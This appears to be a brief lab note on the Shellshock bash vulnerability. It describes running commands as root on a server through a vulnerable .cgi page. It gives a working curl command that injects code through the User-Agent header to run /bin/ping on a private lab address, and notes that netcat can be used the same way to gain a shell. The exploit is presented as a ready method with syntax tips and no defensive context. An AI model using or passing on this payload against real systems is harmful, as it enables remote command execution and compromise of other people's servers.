With this exploit, an attacker is able to run commands as root by curling a webpage with the vulnerability on the server and adding a possibly malicious code onto a .cgi page.

Syntax: #curl -v -A "() { test;}; /bin/ping 192.168.121.129 -c 3" http://192.168.121.128/cgi-bin/sec335.cgi

NOTES: The spacing is very important to the syntax, if the spacing is off it will not run your command remotely. Also, you can put almost any command you want where the command is, for example, attackers can use this exploit to gain a shell with netcat! Lastly, when using this exploit you must you the exact location of the commands to run them (ping is /bin/ping, nc is /bin/nc, etc.) and it must be on a .cgi page.